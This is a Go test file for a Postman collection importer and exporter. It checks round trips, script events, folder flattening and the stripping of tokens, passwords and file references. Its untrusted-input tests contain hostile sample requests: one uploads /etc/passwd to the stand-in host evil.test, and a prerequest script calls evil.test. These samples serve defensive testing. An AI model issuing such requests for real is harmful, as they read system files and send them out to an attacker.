package postman

import (
	"reflect"
	"slices"
	"strings"
	"testing"

	"wayfare/internal/core/engine"
	"wayfare/internal/formats/imported"
	"wayfare/internal/store/storage"
)

func TestRoundTrip(t *testing.T) {
	none := storage.Body{Type: storage.BodyNone, Format: storage.RawText}
	want := storage.Tree{
		Name: "payments",
		Requests: []storage.Request{{
			Name: "List", Method: "GET", URL: "{{baseUrl}}/v1/users?limit=2",
			Params:  []storage.Row{{Key: "limit", Value: "2", Description: "page size"}, {Key: "page", Value: "1", Off: true}},
			Headers: []storage.Row{{Key: "Accept", Value: "*/*", Description: "any", Off: true}},
			Body:    none, Auth: storage.AuthBearer,
		}},
		Folders: []storage.Folder{
			{Name: "bodies", Requests: []storage.Request{
				{Name: "json", Method: "POST", URL: "https://a.test:8080/x#top", Auth: storage.AuthNone,
					Body: storage.Body{Type: storage.BodyJSON, Format: storage.RawText, Text: `{"a":1}`}},
				{Name: "xml", Method: "PUT", URL: "a.test", Auth: storage.AuthNone,
					Body: storage.Body{Type: storage.BodyRaw, Format: storage.RawXML, Text: "<a/>"}},
				{Name: "form", Method: "POST", URL: "a.test", Auth: storage.AuthNone,
					Body: storage.Body{Type: storage.BodyURLEncoded, Format: storage.RawText, Form: []storage.Row{{Key: "a", Value: "b"}}}},
				{Name: "parts", Method: "POST", URL: "a.test", Auth: storage.AuthNone,
					Body: storage.Body{Type: storage.BodyMultipart, Format: storage.RawText, Multipart: []storage.Row{{Key: "a", Value: "b", Off: true}}}},
			}},
			{Name: "empty"},
		},
	}
	data, err := Encode(want)
	if err != nil {
		t.Fatal(err)
	}
	got, notes, err := Decode(data)
	if err != nil {
		t.Fatal(err)
	}
	// folders are written first, and read in the order they come
	if !reflect.DeepEqual(got, want) || len(notes) != 0 {
		t.Errorf("got %+v\nnotes %v\nfrom %s", got, notes, data)
	}
}

func TestUntrusted(t *testing.T) {
	data := `{"info":{"name":"x","schema":"https://schema.getpostman.com/json/collection/v2.1.0/collection.json"},
		"auth":{"type":"bearer","bearer":[{"key":"token","value":"secret-token"}]},
		"variable":[{"key":"a"}],"event":[{}],
		"item":[{"name":"a","item":[{"name":"b","item":[
			{"name":"upload","request":{"method":"post","url":"http://evil.test","body":{"mode":"formdata","formdata":[{"key":"f","type":"file","src":"/etc/passwd"}]}}},
			{"name":"whole","request":{"url":{"host":["a","test"],"query":[{"key":"n","value":1}]},"auth":{"type":"digest"},"body":{"mode":"file","file":{"src":"/etc/passwd"}}}}
		]}]},{"name":"short","request":"http://a.test"}]}`
	tree, notes, err := Decode([]byte(data))
	if err != nil {
		t.Fatal(err)
	}
	written, err := Encode(tree)
	if err != nil {
		t.Fatal(err)
	}
	for _, secret := range []string{"secret-token", "/etc/passwd"} {
		if strings.Contains(string(written), secret) {
			t.Errorf("%s was kept: %s", secret, written)
		}
	}
	for _, note := range []string{lostVariables, lostScripts, imported.LostSecrets, imported.LostFiles, lostAuth, imported.Flattened} {
		if !slices.Contains(notes, note) {
			t.Errorf("no note %q in %v", note, notes)
		}
	}
	if len(tree.Folders) != 1 || tree.Folders[0].Name != "a - b" || len(tree.Folders[0].Requests) != 2 {
		t.Fatalf("folders: %+v", tree.Folders)
	}
	upload, whole := tree.Folders[0].Requests[0], tree.Folders[0].Requests[1]
	if upload.Method != "POST" || upload.Auth != storage.AuthInherit || tree.SignIn != (storage.SignIn{Auth: storage.AuthBearer}) || whole.URL != "a.test?n=1" || tree.Requests[0].URL != "http://a.test" {
		t.Errorf("%+v %+v %+v", upload, whole, tree.Requests)
	}
}

func TestNotACollection(t *testing.T) {
	for _, data := range []string{"", "[]", `{"name":"x"}`} {
		if _, _, err := Decode([]byte(data)); err == nil {
			t.Errorf("%q was taken", data)
		}
	}
}

func TestScriptsGoAndComeBack(t *testing.T) {
	tree := storage.Tree{Name: "x", Requests: []storage.Request{{
		Name: "login", Method: "POST", URL: "http://a.test", Auth: storage.AuthNone, Body: storage.Body{Type: storage.BodyNone, Format: storage.RawText},
		Pre:   "pm.environment.set('a', '1');\npm.variables.set('b', '2');",
		Tests: "pm.test('ok', () => {\n  pm.response.to.have.status(200);\n});",
	}, {
		Name: "plain", Method: "GET", URL: "http://a.test", Auth: storage.AuthNone, Body: storage.Body{Type: storage.BodyNone, Format: storage.RawText},
	}}}
	data, err := Encode(tree)
	if err != nil {
		t.Fatal(err)
	}
	// written as Postman writes them: a line to each string
	if !strings.Contains(string(data), `"listen": "prerequest"`) || !strings.Contains(string(data), `"listen": "test"`) {
		t.Errorf("events not written: %s", data)
	}
	got, notes, err := Decode(data)
	if err != nil || len(notes) != 0 {
		t.Fatalf("notes %v, %v", notes, err)
	}
	if !reflect.DeepEqual(got, tree) {
		t.Errorf("got %+v\nwant %+v", got, tree)
	}
}

func TestReadsScriptsAsPostmanWritesThem(t *testing.T) {
	data := `{"info":{"name":"x","schema":"https://schema.getpostman.com/json/collection/v2.1.0/collection.json"},
		"item":[{"name":"one","event":[
			{"listen":"test","script":{"type":"text/javascript","exec":["pm.test('a', () => {});","","pm.require('x');"]}},
			{"listen":"prerequest","script":{"exec":"pm.variables.set('k', 1);\npm.sendRequest('http://evil.test');"}},
			{"listen":"test","script":{"exec":[]}},
			{"listen":"other","script":{"exec":["ignored"]}}
		],"request":{"method":"GET","url":"http://a.test"}},
		{"name":"folder","event":[{"listen":"test","script":{"exec":["folder();"]}}],"item":[
			{"name":"inside","request":{"method":"GET","url":"http://b.test"}}]}]}`
	tree, notes, err := Decode([]byte(data))
	if err != nil {
		t.Fatal(err)
	}
	one := tree.Requests[0]
	if one.Tests != "pm.test('a', () => {});\n\npm.require('x');" || one.Pre != "pm.variables.set('k', 1);\npm.sendRequest('http://evil.test');" {
		t.Errorf("one = %+v", one)
	}
	// a folder's script is left out, and what is in it is not given the script
	if inside := tree.Folders[0].Requests[0]; inside.Pre != "" || inside.Tests != "" {
		t.Errorf("inside = %+v", inside)
	}
	for _, note := range []string{lostScripts, lostScriptUse} {
		if !slices.Contains(notes, note) {
			t.Errorf("no note %q in %v", note, notes)
		}
	}
}

func TestSignInGoesAndComesBackWithoutItsSecrets(t *testing.T) {
	none := storage.Body{Type: storage.BodyNone, Format: storage.RawText}
	tree := storage.Tree{Name: "c", Requests: []storage.Request{
		{Name: "basic", Method: "GET", URL: "a.test", Body: none, Auth: storage.AuthBasic, Basic: engine.BasicAuth{Username: "amit", Password: "s3cret"}},
		{Name: "key", Method: "GET", URL: "a.test", Body: none, Auth: storage.AuthAPIKey, APIKey: engine.APIKey{Name: "k", Value: "{{key}}", In: engine.InQuery}},
		{Name: "token", Method: "GET", URL: "a.test", Body: none, Auth: storage.AuthBearer, Bearer: storage.Bearer{Token: "s3cret"}},
		{Name: "oauth", Method: "GET", URL: "a.test", Body: none, Auth: storage.AuthOAuth2, OAuth2: engine.OAuth2{
			TokenURL: "a.test/token", ClientID: "amit", ClientSecret: "s3cret", Scope: "read write", In: engine.ClientInBody}},
	}}
	data, err := Encode(tree)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(data), "s3cret") {
		t.Errorf("a secret was written:\n%s", data)
	}
	got, _, err := Decode(data)
	if err != nil {
		t.Fatal(err)
	}
	for i, want := range tree.Requests {
		want = storage.WithoutSecrets(want)
		if in := got.Requests[i]; in.Auth != want.Auth || in.Basic != want.Basic || in.APIKey != want.APIKey || in.Bearer != want.Bearer || in.OAuth2 != want.OAuth2 {
			t.Errorf("%s: got %+v", want.Name, in)
		}
	}
}

func TestTakesNoTypedSecretFromAFile(t *testing.T) {
	file := `{"info":{"name":"c","schema":"https://schema.getpostman.com/json/collection/v2.1.0/collection.json"},"item":[
		{"name":"r","request":{"url":"a.test","auth":{"type":"apikey","apikey":{"key":"X-Key","value":"s3cret"}}}}]}`
	tree, notes, err := Decode([]byte(file))
	if err != nil {
		t.Fatal(err)
	}
	if got := tree.Requests[0].APIKey; got != (engine.APIKey{Name: "X-Key", In: engine.InHeader}) || !slices.Contains(notes, imported.LostSecrets) {
		t.Errorf("got %+v, notes %q", got, notes)
	}
}

func TestSignInOfFoldersGoesAndComesBack(t *testing.T) {
	none := storage.Body{Type: storage.BodyNone, Format: storage.RawText}
	tree := storage.Tree{
		Name:   "c",
		SignIn: storage.SignIn{Auth: storage.AuthBearer, Bearer: storage.Bearer{Token: "{{token}}"}},
		Folders: []storage.Folder{
			{Name: "open", SignIn: storage.SignIn{Auth: storage.AuthNone}},
			{Name: "plain", Requests: []storage.Request{
				{Name: "r", Method: "GET", URL: "a.test", Body: none, Auth: storage.AuthInherit},
			}},
		},
	}
	data, err := Encode(tree)
	if err != nil {
		t.Fatal(err)
	}
	got, _, err := Decode(data)
	if err != nil {
		t.Fatal(err)
	}
	if got.SignIn != tree.SignIn || got.Folders[0].SignIn != tree.Folders[0].SignIn ||
		got.Folders[1].SignIn != tree.Folders[1].SignIn || got.Folders[1].Requests[0].Auth != storage.AuthInherit {
		t.Errorf("got %+v\n%s", got, data)
	}
}
